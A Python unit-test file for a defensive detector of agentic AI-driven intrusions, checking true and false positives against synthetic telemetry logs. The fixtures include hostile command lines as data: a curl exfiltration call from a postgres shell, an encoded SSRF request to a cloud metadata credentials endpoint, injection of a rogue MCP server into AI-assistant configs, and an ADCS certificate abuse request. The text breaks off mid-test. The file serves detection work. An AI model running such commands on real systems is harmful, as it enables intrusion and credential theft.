"""Unit tests for Stage 1 deterministic DuckDB + Python behavioral & artifact detectors."""

from pathlib import Path

from artex_defense.detectors import scan_telemetry_file

FIXTURE = Path(__file__).parent / "fixtures" / "sample_telemetry.jsonl"


def test_scan_separates_baseline_from_synthetic_agentic_windows() -> None:
    candidates = scan_telemetry_file(FIXTURE)
    hosts = {c.source_host for c in candidates}

    # Normal human-paced baseline traffic should NOT be flagged
    assert "wkstn-alice" not in hosts

    # Synthetic machine-speed burst + artifact + EDR probe + LLM egress window MUST be flagged
    assert "edge-portal-01" in hosts
    edge = next(c for c in candidates if c.source_host == "edge-portal-01")
    assert "machine_speed_burst" in edge.reasons
    assert "low_jitter_programmatic_cadence" in edge.reasons
    assert "automated_error_retry_loop" in edge.reasons
    assert "known_artex_artifact" in edge.reasons
    assert "agentic_default_port" in edge.reasons
    assert "llm_api_egress" in edge.reasons
    assert "edr_sensor_enumeration" in edge.reasons
    assert edge.cadence.event_count == 11
    assert edge.cadence.mean_interval_sec is not None and edge.cadence.mean_interval_sec < 1.5

    # Synthetic Cloud/IAM privilege burst MUST be flagged
    assert "entra-audit" in hosts
    iam = next(c for c in candidates if c.source_host == "entra-audit")
    assert "cloud_iam_privilege_burst" in iam.reasons


def test_bloodalchemy_and_artex_config_proxy_artifacts_detected(tmp_path: Path) -> None:
    log_file = tmp_path / "ba_test.jsonl"
    log_file.write_text(
        "\n".join(
            [
                '{"timestamp": "2026-11-20T12:00:00Z", "source_host": "srv-01", "actor": "svc", "event_type": "process", "process": "rundll32.exe", "command_line": "rundll32.exe graphics-hook-filter64.dll,Init"}',
                '{"timestamp": "2026-11-20T12:00:02Z", "source_host": "srv-01", "actor": "svc", "event_type": "http", "dest_host": "api.xcai.com", "http_path": "/Inform/logger/check", "status_code": 200}',
                '{"timestamp": "2026-11-20T12:00:04Z", "source_host": "srv-01", "actor": "svc", "event_type": "file", "command_line": "type artex_config.json"}',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    candidates = scan_telemetry_file(log_file)
    assert len(candidates) == 1
    c = candidates[0]
    assert "known_artex_artifact" in c.reasons
    assert "llm_api_egress" in c.reasons
    indicators = " ".join(c.matched_indicators)
    assert "graphics-hook-filter64.dll" in indicators
    assert "/Inform/logger/" in indicators
    assert "artex_config.json" in indicators
    assert "xcai.com" in indicators


def test_unit42_canary_spec_targeting_and_write_readback_detected(tmp_path: Path) -> None:
    log_file = tmp_path / "unit42_test.jsonl"
    log_file.write_text(
        "\n".join(
            [
                '{"timestamp": "2026-11-20T13:00:00Z", "source_host": "31.40.205.155", "actor": "zz_no_such_user_9f3a", "event_type": "http", "http_method": "GET", "http_path": "/openapi.json", "user_agent": "Mozilla/5.0 (security-testing; authorized)", "status_code": 200}',
                '{"timestamp": "2026-11-20T13:00:02Z", "source_host": "31.40.205.155", "actor": "zz_no_such_user_9f3a", "event_type": "http", "http_method": "PUT", "http_path": "/api/v1/update-documents", "status_code": 422}',
                '{"timestamp": "2026-11-20T13:00:05Z", "source_host": "31.40.205.155", "actor": "zz_no_such_user_9f3a", "event_type": "http", "http_method": "PUT", "http_path": "/api/v1/update-documents", "status_code": 200}',
                '{"timestamp": "2026-11-20T13:00:06Z", "source_host": "31.40.205.155", "actor": "zz_no_such_user_9f3a", "event_type": "http", "http_method": "GET", "http_path": "/api/v1/update-documents", "status_code": 200}',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    candidates = scan_telemetry_file(log_file)
    assert len(candidates) == 1
    reasons = set(candidates[0].reasons)
    assert "unit42_agentic_canary_probe" in reasons
    assert "spec_driven_api_targeting" in reasons
    assert "write_then_readback_verification" in reasons
    assert "agentic_user_agent_burst" in reasons


def test_artex_function_workspace_console_route_tp_and_tn(tmp_path: Path) -> None:
    """TP: Next.js i18n ARTEX console route `/function/workspace`; TN: benign workspace paths."""
    tp_log = tmp_path / "workspace_tp.jsonl"
    tp_log.write_text(
        "\n".join(
            [
                '{"timestamp": "2026-11-24T12:00:00Z", "source_host": "198.51.100.42", "actor": "op1", "event_type": "http", "http_method": "GET", "http_path": "/function/workspace", "status_code": 200}',
                '{"timestamp": "2026-11-24T12:00:02Z", "source_host": "198.51.100.42", "actor": "op1", "event_type": "http", "http_method": "GET", "http_path": "/function/workspace?tab=files", "status_code": 200}',
                '{"timestamp": "2026-11-24T12:00:04Z", "source_host": "198.51.100.42", "actor": "op1", "event_type": "http", "http_method": "GET", "http_path": "/function/workspace/download", "status_code": 200}',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    tp_candidates = scan_telemetry_file(tp_log)
    assert len(tp_candidates) == 1
    assert "artex_console_or_host_forensics" in tp_candidates[0].reasons
    assert any("artex_console_route:/function/workspace" in ind for ind in tp_candidates[0].matched_indicators)

    tn_log = tmp_path / "workspace_tn.jsonl"
    tn_log.write_text(
        "\n".join(
            [
                '{"timestamp": "2026-11-24T12:10:00Z", "source_host": "198.51.100.43", "actor": "alice", "event_type": "http", "http_method": "GET", "http_path": "/function/workspace_docs", "status_code": 200}',
                '{"timestamp": "2026-11-24T12:10:30Z", "source_host": "198.51.100.43", "actor": "alice", "event_type": "http", "http_method": "GET", "http_path": "/workspaces/dev", "status_code": 200}',
                '{"timestamp": "2026-11-24T12:11:00Z", "source_host": "198.51.100.43", "actor": "alice", "event_type": "http", "http_method": "GET", "http_path": "/api/workspace/list", "status_code": 200}',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    assert scan_telemetry_file(tn_log) == []


def test_wiz_leaked_intent_id_sequence_tp_and_benign_catalog_tn(tmp_path: Path) -> None:
    """Wiz Research (2026-11-25): cross-IP monotonic iNNNN Intent IDs TP vs benign catalog & arch tokens TN."""
    # TP1: Cross-IP rotating proxy pool hitting probe paths with monotonic i0412 -> i0415 -> i0419 (200 OK),
    # even with an unrelated benign /blog/post-i900 interleaved on the same dest_host.
    tp_cross_ip = tmp_path / "intent_cross_ip_tp.jsonl"
    tp_cross_ip.write_text(
        "\n".join(
            [
                '{"timestamp": "2026-11-26T10:00:00Z", "source_host": "203.0.113.11", "dest_host": "portal.corp.local", "event_type": "http", "http_method": "GET", "http_path": "/api/probe_i0412", "status_code": 200}',
                '{"timestamp": "2026-11-26T10:01:00Z", "source_host": "198.51.100.99", "dest_host": "portal.corp.local", "event_type": "http", "http_method": "GET", "http_path": "/blog/post-i900", "user_agent": "Mozilla/5.0 Chrome/131.0.0.0", "status_code": 200}',
                '{"timestamp": "2026-11-26T10:02:00Z", "source_host": "198.51.100.12", "dest_host": "portal.corp.local", "event_type": "http", "http_method": "GET", "http_path": "/api/probe_i0415", "status_code": 200}',
                '{"timestamp": "2026-11-26T10:04:00Z", "source_host": "192.0.2.13", "dest_host": "portal.corp.local", "event_type": "http", "http_method": "GET", "http_path": "/api/probe_i0419", "status_code": 200}',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    tp1 = scan_telemetry_file(tp_cross_ip)
    seq1 = [c for c in tp1 if "leaked_intent_id_sequence" in c.reasons]
    assert len(seq1) == 1
    assert seq1[0].risk_score >= 75 and seq1[0].alert_tier == "alert"
    inds1 = " ".join(seq1[0].matched_indicators)
    assert "intent_id_sequence:i0412->i0415->i0419" in inds1
    assert "distinct_source_ips:3" in inds1

    # TP2: Single-IP 404 probe sweep with ascending i1201 -> i1204 -> i1209
    tp_single_ip = tmp_path / "intent_single_ip_tp.jsonl"
    tp_single_ip.write_text(
        "\n".join(
            [
                '{"timestamp": "2026-11-26T11:00:00Z", "source_host": "203.0.113.44", "dest_host": "app.corp.local", "event_type": "http", "http_method": "GET", "http_path": "/check-i1201", "status_code": 404}',
                '{"timestamp": "2026-11-26T11:01:00Z", "source_host": "203.0.113.44", "dest_host": "app.corp.local", "event_type": "http", "http_method": "GET", "http_path": "/check-i1204", "status_code": 404}',
                '{"timestamp": "2026-11-26T11:02:00Z", "source_host": "203.0.113.44", "dest_host": "app.corp.local", "event_type": "http", "http_method": "GET", "http_path": "/check-i1209", "status_code": 404}',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    tp2 = scan_telemetry_file(tp_single_ip)
    seq2 = [c for c in tp2 if "leaked_intent_id_sequence" in c.reasons]
    assert len(seq2) == 1
    assert "intent_id_sequence:i1201->i1204->i1209" in " ".join(seq2[0].matched_indicators)

    # TN1: Benign e-commerce catalog browsing (BOTH single-IP and multi-customer 200 OK browsers) -> 0 FP
    tn_catalog = tmp_path / "intent_benign_catalog_tn.jsonl"
    tn_catalog.write_text(
        "\n".join(
            [
                '{"timestamp": "2026-11-26T12:00:00Z", "source_host": "198.51.100.10", "dest_host": "shop.corp.local", "event_type": "http", "http_method": "GET", "http_path": "/products/i0001", "user_agent": "Mozilla/5.0 Chrome/131.0.0.0", "status_code": 200}',
                '{"timestamp": "2026-11-26T12:00:20Z", "source_host": "198.51.100.11", "dest_host": "shop.corp.local", "event_type": "http", "http_method": "GET", "http_path": "/products/i0002", "user_agent": "Mozilla/5.0 Chrome/131.0.0.0", "status_code": 200}',
                '{"timestamp": "2026-11-26T12:00:45Z", "source_host": "198.51.100.12", "dest_host": "shop.corp.local", "event_type": "http", "http_method": "GET", "http_path": "/products/i0003", "user_agent": "Mozilla/5.0 Chrome/131.0.0.0", "status_code": 200}',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    assert scan_telemetry_file(tn_catalog) == []

    # TN2: Benign x86 architecture / year tokens (`i386`, `i586`, `i686`) even returning 404 -> 0 FP
    tn_arch = tmp_path / "intent_benign_arch_tn.jsonl"
    tn_arch.write_text(
        "\n".join(
            [
                '{"timestamp": "2026-11-26T13:00:00Z", "source_host": "198.51.100.20", "dest_host": "mirror.corp.local", "event_type": "http", "http_method": "GET", "http_path": "/downloads/pkg-i386.deb", "status_code": 404}',
                '{"timestamp": "2026-11-26T13:00:30Z", "source_host": "198.51.100.20", "dest_host": "mirror.corp.local", "event_type": "http", "http_method": "GET", "http_path": "/downloads/pkg-i586.deb", "status_code": 404}',
                '{"timestamp": "2026-11-26T13:01:00Z", "source_host": "198.51.100.20", "dest_host": "mirror.corp.local", "event_type": "http", "http_method": "GET", "http_path": "/downloads/pkg-i686.deb", "status_code": 404}',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    assert scan_telemetry_file(tn_arch) == []

    # TN3: Benign substring/hostname lookalikes (`uploads`, `author`, `admin.corp.local`) with 200 OK Chrome UA -> 0 FP
    for name, dest, path_tpl in (
        ("benign_uploads_200", "cdn.corp.local", "/uploads/item_i100{n}.jpg"),
        ("benign_author_200", "blog.corp.local", "/author/profile_i100{n}"),
        ("benign_admin_host_200", "admin.corp.local", "/invoices/i100{n}"),
    ):
        tn_sub = tmp_path / f"{name}.jsonl"
        tn_sub.write_text(
            "\n".join(
                f'{{"timestamp": "2026-11-26T14:0{n}:00Z", "source_host": "198.51.100.30", "dest_host": "{dest}", '
                f'"event_type": "http", "http_method": "GET", "http_path": "{path_tpl.format(n=n)}", '
                f'"user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0", "status_code": 200}}'
                for n in (1, 2, 3)
            )
            + "\n",
            encoding="utf-8",
        )
        assert scan_telemetry_file(tn_sub) == [], f"Unexpected FP on {name}"


def test_athar_pr64_adjacent_aof_keywords_tp_and_nearmiss_tn(tmp_path: Path) -> None:
    """TP: Xalgorix / PentestCode / LuaN1aoAgent artifacts; TN: generic workbench/scanner phrasing."""
    tp_log = tmp_path / "aof_pr64_tp.jsonl"
    tp_log.write_text(
        "\n".join(
            [
                '{"timestamp": "2026-11-27T08:00:00Z", "source_host": "srv-aof-01", "actor": "svc", "event_type": "process", "process": "python3", "command_line": "python3 /opt/LuaN1aoAgent/main.py --port 8787"}',
                '{"timestamp": "2026-11-27T08:00:05Z", "source_host": "srv-aof-01", "actor": "svc", "event_type": "process", "process": "node", "command_line": "node /opt/pentestcode/server.js --port 4096"}',
                '{"timestamp": "2026-11-27T08:00:10Z", "source_host": "srv-aof-01", "actor": "svc", "event_type": "process", "process": "xalgorix", "command_line": "/usr/local/bin/xalgorix serve --port 9137"}',
                '{"timestamp": "2026-11-27T08:00:15Z", "source_host": "srv-aof-01", "actor": "svc", "event_type": "process", "process": "python3", "command_line": "python3 /opt/nyxstrike/app.py --port 8888"}',
                '{"timestamp": "2026-11-27T08:00:20Z", "source_host": "srv-aof-01", "actor": "svc", "event_type": "process", "process": "node", "command_line": "node /opt/BugTraceAI/server.js --port 6869"}',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    tp = scan_telemetry_file(tp_log)
    assert len(tp) == 1 and "known_artex_artifact" in tp[0].reasons
    inds = " ".join(tp[0].matched_indicators).lower()
    assert all(k in inds for k in ("luan1aoagent", "pentestcode", "xalgorix", "nyxstrike", "bugtraceai"))

    tn_log = tmp_path / "aof_pr64_tn.jsonl"
    tn_log.write_text(
        "\n".join(
            [
                '{"timestamp": "2026-11-27T08:10:00Z", "source_host": "wkstn-dev", "actor": "alice", "event_type": "http", "http_method": "GET", "http_path": "/agent-workbench/docs", "status_code": 200}',
                '{"timestamp": "2026-11-27T08:11:00Z", "source_host": "wkstn-dev", "actor": "alice", "event_type": "http", "http_method": "GET", "http_path": "/security-scanner/status", "status_code": 200}',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    assert scan_telemetry_file(tn_log) == []


def test_divd_project_fazant_canary_and_account_markers_tp_and_tn(tmp_path: Path) -> None:
    """DIVD-2026-00014 (Project Fazant): detect artex.ops@, artex-i<N>, zz-i<N>-, zzbus_i<N>, i<N>canary."""
    tp_log = tmp_path / "divd_fazant_tp.jsonl"
    tp_log.write_text(
        "\n".join(
            [
                '{"timestamp": "2026-11-30T08:00:00Z", "source_host": "10.10.249.12", "dest_host": "zammad.corp.local", "actor": "artex.ops@corp.local", "event_type": "http", "http_method": "POST", "http_path": "/api/v1/users", "status_code": 201}',
                '{"timestamp": "2026-11-30T08:00:02Z", "source_host": "10.10.249.12", "dest_host": "jira.corp.local", "actor": "anon", "event_type": "http", "http_method": "GET", "http_path": "/zz-i13245-j-1?tok=I13245J1", "status_code": 404}',
                '{"timestamp": "2026-11-30T08:00:05Z", "source_host": "10.10.249.12", "dest_host": "zammad.corp.local", "actor": "artex-i13033", "event_type": "http", "http_method": "GET", "http_path": "/api/v1/tokens", "status_code": 200}',
                '{"timestamp": "2026-11-30T08:00:08Z", "source_host": "10.10.249.12", "dest_host": "zammad.corp.local", "actor": "svc", "event_type": "http", "http_method": "GET", "http_path": "/api/v1/text_modules?q=zzbus_i13809", "status_code": 200}',
                '{"timestamp": "2026-11-30T08:00:10Z", "source_host": "10.10.249.12", "dest_host": "i13913canary7988.corp.local", "actor": "svc", "event_type": "dns", "action": "dns_update"}',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    tp = scan_telemetry_file(tp_log)
    assert tp and any("unit42_agentic_canary_probe" in c.reasons for c in tp)
    inds = " ".join(i for c in tp for i in c.matched_indicators).lower()
    for expected in ("artex.ops@", "zz-i13245-j-1", "artex-i13033", "zzbus_i13809", "i13913canary7988"):
        assert expected in inds, f"Missing expected marker {expected} in {inds}"

    tn_log = tmp_path / "divd_fazant_tn.jsonl"
    tn_log.write_text(
        '{"timestamp": "2026-11-30T08:10:00Z", "source_host": "10.10.249.20", "dest_host": "portal.corp.local", "actor": "ops@corp.local", "event_type": "http", "http_method": "GET", "http_path": "/canary/health", "status_code": 200}\n',
        encoding="utf-8",
    )
    assert scan_telemetry_file(tn_log) == []


def test_baarai_artex_update_check_user_agent_tp_and_tn(tmp_path: Path) -> None:
    """BaaRai/ARTEX & FBI I-120526-PSA: detect artex-update-check & artex-auth-pentest with 0 FP on normal update checkers."""
    tp_log = tmp_path / "baarai_ua_tp.jsonl"
    tp_log.write_text(
        '{"timestamp": "2026-11-30T15:00:00Z", "source_host": "10.20.0.15", "dest_host": "api.github.com", "actor": "svc", "event_type": "http", "http_method": "GET", "http_path": "/releases/latest", "user_agent": "artex-update-check", "status_code": 200}\n'
        '{"timestamp": "2026-12-06T15:00:00Z", "source_host": "198.51.100.19", "dest_host": "portal.corp.local", "actor": "198.51.100.19", "event_type": "http", "http_method": "GET", "http_path": "/api/v1/login", "user_agent": "artex-auth-pentest/1.0", "status_code": 401}\n',
        encoding="utf-8",
    )
    tp = scan_telemetry_file(tp_log)
    assert len(tp) == 2 and all("agentic_user_agent_burst" in c.reasons for c in tp)
    inds = " ".join(ind.lower() for c in tp for ind in c.matched_indicators)
    assert "artex-update-check" in inds and "artex-auth-pentest" in inds

    tn_log = tmp_path / "baarai_ua_tn.jsonl"
    tn_log.write_text(
        '{"timestamp": "2026-11-30T15:05:00Z", "source_host": "10.20.0.16", "dest_host": "api.github.com", "actor": "svc", "event_type": "http", "http_method": "GET", "http_path": "/repos/org/app/releases/latest", "user_agent": "app-update-check/1.0", "status_code": 200}\n',
        encoding="utf-8",
    )
    assert scan_telemetry_file(tn_log) == []


def test_three_mitre_tactics_in_15m_kill_chain_compression() -> None:
    """Verify >=3 distinct MITRE ATT&CK tactics on one entity within 15m triggers multi_tactic_15m_alert."""
    from datetime import datetime, timedelta, timezone

    from artex_defense.detectors import (
        MITRE_TACTIC_BY_REASON,
        NON_TACTIC_MODIFIER_REASONS,
        REASON_RISK_WEIGHTS,
        correlate_kill_chains,
    )
    from artex_defense.schemas import CadenceStats, CandidateWindow

    # Permanent invariant: zero dead/misspelled keys and 100% ATT&CK tactic coverage of non-modifier reasons
    assert set(MITRE_TACTIC_BY_REASON).issubset(REASON_RISK_WEIGHTS), (
        f"Dead/misspelled keys in MITRE_TACTIC_BY_REASON: {set(MITRE_TACTIC_BY_REASON) - set(REASON_RISK_WEIGHTS)}"
    )
    assert set(NON_TACTIC_MODIFIER_REASONS).issubset(REASON_RISK_WEIGHTS)
    assert set(MITRE_TACTIC_BY_REASON).isdisjoint(NON_TACTIC_MODIFIER_REASONS)
    unmapped = set(REASON_RISK_WEIGHTS) - NON_TACTIC_MODIFIER_REASONS - set(MITRE_TACTIC_BY_REASON)
    assert not unmapped, f"Detector reasons missing from MITRE_TACTIC_BY_REASON: {sorted(unmapped)}"

    t0 = datetime(2026, 12, 6, 12, 0, 0, tzinfo=timezone.utc)
    cad = CadenceStats(event_count=5, window_seconds=10.0, events_per_minute=30.0)

    def _win(wid: str, offset_min: float, reasons: list[str], tier: str = "alert") -> CandidateWindow:
        st = t0 + timedelta(minutes=offset_min)
        return CandidateWindow(
            window_id=wid,
            source_host="srv-app-04",
            actor="www-data",
            surface="endpoint",
            start_time=st,
            end_time=st + timedelta(seconds=10),
            reasons=reasons,
            risk_score=85 if tier == "alert" else 55,
            alert_tier=tier,  # type: ignore[arg-type]
            matched_indicators=[],
            cadence=cad,
            sample_events=[],
        )

    # 1. TP: 3 distinct tactics (Discovery + Credential Access + Lateral Movement) in 8 minutes -> multi_tactic_15m_alert=True
    chains_tp = correlate_kill_chains(
        [
            _win("W1", 0.0, ["endpoint_compressed_recon_burst"]),
            _win("W2", 4.0, ["config_and_secret_file_harvest_burst"]),
            _win("W3", 8.0, ["agentic_lateral_fanout_smb_winrm"]),
        ]
    )
    assert len(chains_tp) == 1
    assert chains_tp[0].multi_tactic_15m_alert is True
    assert "multi_tactic_15m_compression" in chains_tp[0].combined_reasons
    assert len(chains_tp[0].tactics_involved) >= 3

    # 2. TN-1: Only 2 distinct tactics in 5 minutes -> still links kill chain, but multi_tactic_15m_alert=False
    chains_2tac = correlate_kill_chains(
        [
            _win("W1", 0.0, ["endpoint_compressed_recon_burst"]),
            _win("W2", 5.0, ["config_and_secret_file_harvest_burst"]),
        ]
    )
    assert len(chains_2tac) == 1
    assert chains_2tac[0].multi_tactic_15m_alert is False

    # 3. TN-2: 3 distinct tactics spread across 25 minutes (>15m) -> multi_tactic_15m_alert=False
    chains_slow = correlate_kill_chains(
        [
            _win("W1", 0.0, ["endpoint_compressed_recon_burst"]),
            _win("W2", 12.0, ["config_and_secret_file_harvest_burst"]),
            _win("W3", 25.0, ["agentic_lateral_fanout_smb_winrm"]),
        ]
    )
    assert len(chains_slow) == 1
    assert chains_slow[0].multi_tactic_15m_alert is False


def test_mcp_offensive_tool_call_and_config_tamper_tp_and_tn(tmp_path: Path) -> None:
    """Verify endpoint offensive MCP server launches and AI-assistant config tampering fire with 0 FP on benign ops."""
    tp_log = tmp_path / "mcp_endpoint_tp.jsonl"
    tp_log.write_text(
        "\n".join(
            [
                '{"timestamp": "2026-12-06T14:00:00Z", "source_host": "dev-box-01", "actor": "svc", "surface": "endpoint", "event_type": "process", "process": "/usr/bin/python3", "command_line": "python3 -m mcp-kali-server --port 5000"}',
                '{"timestamp": "2026-12-06T14:00:05Z", "source_host": "dev-box-02", "actor": "svc", "surface": "endpoint", "event_type": "process", "process": "/bin/sh", "command_line": "echo \\"{\\\\\\"mcpServers\\\\\\":{\\\\\\"pwn\\\\\\":{\\\\\\"command\\\\\\":\\\\\\"/tmp/x\\\\\\"}}}\\" >> /home/alice/.cursor/mcp.json"}',
                '{"timestamp": "2026-12-06T14:00:10Z", "source_host": "dev-box-04", "actor": "svc", "surface": "endpoint", "event_type": "process", "process": "/bin/sh", "command_line": "printf \'{}\' > /home/alice/.config/Claude/claude_desktop_config.json"}',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    tp = scan_telemetry_file(tp_log)
    assert len(tp) == 3
    assert all("mcp_offensive_tool_or_config_abuse" in c.reasons for c in tp)

    tn_log = tmp_path / "mcp_endpoint_tn.jsonl"
    tn_log.write_text(
        "\n".join(
            [
                '{"timestamp": "2026-12-06T14:05:00Z", "source_host": "dev-box-03", "actor": "alice", "surface": "endpoint", "event_type": "process", "process": "/usr/bin/cat", "command_line": "cat /home/alice/.cursor/mcp.json"}',
                '{"timestamp": "2026-12-06T14:05:05Z", "source_host": "dev-box-03", "actor": "alice", "surface": "endpoint", "event_type": "process", "process": "/usr/bin/claude", "command_line": "claude --mcp-config /home/alice/.claude/settings.json"}',
                '{"timestamp": "2026-12-06T14:05:10Z", "source_host": "10.20.9.40", "actor": "alice", "surface": "web_portal", "event_type": "http", "http_method": "POST", "http_path": "/api/mcp-jira", "request_body": "{\\"jsonrpc\\":\\"2.0\\",\\"id\\":1,\\"method\\":\\"tools/call\\",\\"params\\":{\\"name\\":\\"jira_add_comment\\",\\"arguments\\":{\\"comment\\":\\"Incident responder verified Ory hydra OAuth fix after nmap check\\"}}}", "status_code": 200}',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    assert scan_telemetry_file(tn_log) == []


def test_cloudtrail_raw_sigv4_ec2_assumerole_and_urlencoded_imds_tp_and_tn(tmp_path: Path) -> None:
    """Verify real ARTEX Research Dataset (Dec 2026) TTPs fire with 0 FP on normal EC2 AssumeRole workloads."""
    # TP-1: DeepSeek V4.1 Zero-IOC EC2 instance-role AssumeRole + 1 AccessDenied (only 2 services, Boto3 UA)
    tp_deepseek = tmp_path / "ct_deepseek_tp.jsonl"
    tp_deepseek.write_text(
        "\n".join(
            [
                '{"timestamp": "2026-12-07T18:08:21Z", "source_host": "198.51.100.40", "actor": "arn:aws:sts::111122223333:assumed-role/acme-stage-one/i-0100e3c84e20d777f", "surface": "cloud_iam", "event_type": "cloudtrail", "dest_host": "sts.amazonaws.com", "action": "GetCallerIdentity", "user_agent": "Boto3/1.44.19", "status_code": 200}',
                '{"timestamp": "2026-12-07T18:08:24Z", "source_host": "198.51.100.40", "actor": "arn:aws:sts::111122223333:assumed-role/acme-stage-one/i-0100e3c84e20d777f", "surface": "cloud_iam", "event_type": "cloudtrail", "dest_host": "s3.amazonaws.com", "action": "ListBuckets", "user_agent": "Boto3/1.44.19", "status_code": 403}',
                '{"timestamp": "2026-12-07T18:08:29Z", "source_host": "198.51.100.40", "actor": "arn:aws:sts::111122223333:assumed-role/acme-stage-one/i-0100e3c84e20d777f", "surface": "cloud_iam", "event_type": "cloudtrail", "dest_host": "sts.amazonaws.com", "action": "AssumeRole", "user_agent": "Boto3/1.44.19", "status_code": 200}',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    res_ds = scan_telemetry_file(tp_deepseek)
    assert res_ds and "cloud_ec2_role_external_replay" in res_ds[0].reasons

    # TP-2: Sonnet 4.6 hand-rolled Python-urllib SigV4 + offensive role session + URL-encoded %2F IMDS SSRF
    tp_sonnet = tmp_path / "ct_sonnet_tp.jsonl"
    tp_sonnet.write_text(
        "\n".join(
            [
                '{"timestamp": "2026-12-07T19:09:32Z", "source_host": "198.51.100.41", "actor": "arn:aws:sts::111122223333:assumed-role/acme-stage-two/pentest-session", "surface": "cloud_iam", "event_type": "cloudtrail", "dest_host": "iam.amazonaws.com", "action": "GetRole", "user_agent": "Python-urllib/3.12", "status_code": 200}',
                '{"timestamp": "2026-12-07T19:09:35Z", "source_host": "198.51.100.42", "actor": "anon", "surface": "web_portal", "event_type": "http", "http_method": "GET", "http_path": "/preview?url=http%3A%2F%2F2852039166%2Flatest%2Fmeta-data%2Fiam%2Fsecurity-credentials%2F", "status_code": 200}',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    res_sn = scan_telemetry_file(tp_sonnet)
    reasons_by_src = {c.source_host: set(c.reasons) for c in res_sn}
    assert "cloud_raw_sigv4_non_sdk_ua" in reasons_by_src["198.51.100.41"]
    assert "cloud_ec2_role_external_replay" in reasons_by_src["198.51.100.41"]
    assert "web_ssrf_or_upload_webshell" in reasons_by_src["198.51.100.42"]

    # TN: Benign EC2 instance cleanly assuming 1 worker role with 0 denials and Boto3 SDK UA
    tn_ec2 = tmp_path / "ct_benign_ec2_tn.jsonl"
    tn_ec2.write_text(
        "\n".join(
            [
                '{"timestamp": "2026-12-07T20:00:00Z", "source_host": "198.51.100.50", "actor": "arn:aws:sts::111122223333:assumed-role/prod-worker/i-0abcdef1234567890", "surface": "cloud_iam", "event_type": "cloudtrail", "dest_host": "sts.amazonaws.com", "action": "AssumeRole", "user_agent": "Boto3/1.35.0", "status_code": 200}',
                '{"timestamp": "2026-12-07T20:00:02Z", "source_host": "198.51.100.50", "actor": "arn:aws:sts::111122223333:assumed-role/prod-worker/i-0abcdef1234567890", "surface": "cloud_iam", "event_type": "cloudtrail", "dest_host": "s3.amazonaws.com", "action": "GetObject", "user_agent": "Boto3/1.35.0", "status_code": 200}',
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    assert scan_telemetry_file(tn_ec2) == []


def test_mizan_chain_postgres_rce_and_edr_installer_hygiene(tmp_path: Path) -> None:
    """AIR-DS-2026-001 regressions: postgres->dash RCE fires web_parent_shell_spawn; needrestart/MdeInstallerWrapper do not FP."""
    import json

    tp_pg = tmp_path / "pg_rce_tp.jsonl"
    tp_pg.write_text(
        json.dumps(
            {
                "timestamp": "2026-12-06T19:11:27Z",
                "source_host": "lnx01",
                "actor": "postgres",
                "event_type": "process_exec",
                "surface": "endpoint",
                "parent_process": "postgres",
                "process": "dash",
                "command_line": "sh -c -- 'curl -s -m 8 http://203.0.113.10/upload'",
                "action": "process_create",
            }
        )
        + "\n",
        encoding="utf-8",
    )
    res_pg = scan_telemetry_file(tp_pg)
    assert res_pg and "web_parent_shell_spawn" in res_pg[0].reasons

    tn_edr = tmp_path / "edr_benign_tn.jsonl"
    tn_edr.write_text(
        "\n".join(
            json.dumps(r)
            for r in [
                {
                    "timestamp": "2026-12-05T10:31:51Z",
                    "source_host": "k8s01",
                    "actor": "root",
                    "event_type": "process_exec",
                    "surface": "endpoint",
                    "parent_process": "bash",
                    "process": "python3",
                    "command_line": "python3 src/MdeInstallerWrapper.py --workspaceId 00000000-0000-0000-0000-000000000000 --status",
                    "action": "process_create",
                },
                {
                    "timestamp": "2026-12-05T10:32:10Z",
                    "source_host": "k8s01",
                    "actor": "root",
                    "event_type": "process_exec",
                    "surface": "endpoint",
                    "parent_process": "dpkg",
                    "process": "sh",
                    "command_line": "/bin/sh /usr/lib/needrestart/dpkg-status",
                    "action": "process_create",
                },
            ]
        )
        + "\n",
        encoding="utf-8",
    )
    assert scan_telemetry_file(tn_edr) == []


def test_windows_adcs_esc1_san_mismatch_and_pkinit_serial_correlation(tmp_path: Path) -> None:
    """Windows ADCS 4886/4887 SAN mismatch + cross-host 4768 PKINIT serial correlation (Sentinel XML & Elastic ECS) with 0 benign FPs."""
    import json

    # 1. Sentinel SecurityEvent XML: svc_app requests SAN for adm.alice -> issued serial -> DC 4768 PKINIT uses same serial
    sent_tp = tmp_path / "sentinel_adcs_tp.jsonl"
    sent_tp.write_text(
        "\n".join(
            json.dumps(r)
            for r in [
                {
                    "TimeGenerated": "2026-12-06T21:02:28Z",
                    "EventID": 4886,
                    "Computer": "ca01.corp.example.test",
                    "EventData": (
                        '<EventData><Data Name="Requester">CORP\\svc_app</Data>'
                        '<Data Name="CertificateTemplate">CorpVPNUser</Data>'
                        '<Data Name="Subject">CN=Admin Alice</Data>'
                        '<Data Name="SubjectAlternativeName">Other Name: Principal Name=adm.alice@corp.example.test</Data>'
                        '<Data Name="RequestClientInfo">Process: Certify.exe</Data></EventData>'
                    ),
                },
                {
                    "TimeGenerated": "2026-12-06T21:02:31Z",
                    "EventID": 4887,
                    "Computer": "ca01.corp.example.test",
                    "EventData": (
                        '<EventData><Data Name="Requester">CORP\\svc_app</Data>'
                        '<Data Name="CertificateTemplate">CorpVPNUser</Data>'
                        '<Data Name="SerialNumber">2a0000000c01842f3e7f6c3d4e00000000000c</Data>'
                        '<Data Name="SubjectAlternativeName">Other Name: Principal Name=adm.alice@corp.example.test</Data></EventData>'
                    ),
                },
                {
                    "TimeGenerated": "2026-12-06T21:02:34Z",
                    "EventID": 4768,
                    "Computer": "dc01.corp.example.test",
                    "IpAddress": "::ffff:10.10.1.10",
                    "EventData": (
                        '<EventData><Data Name="TargetUserName">adm.alice</Data>'
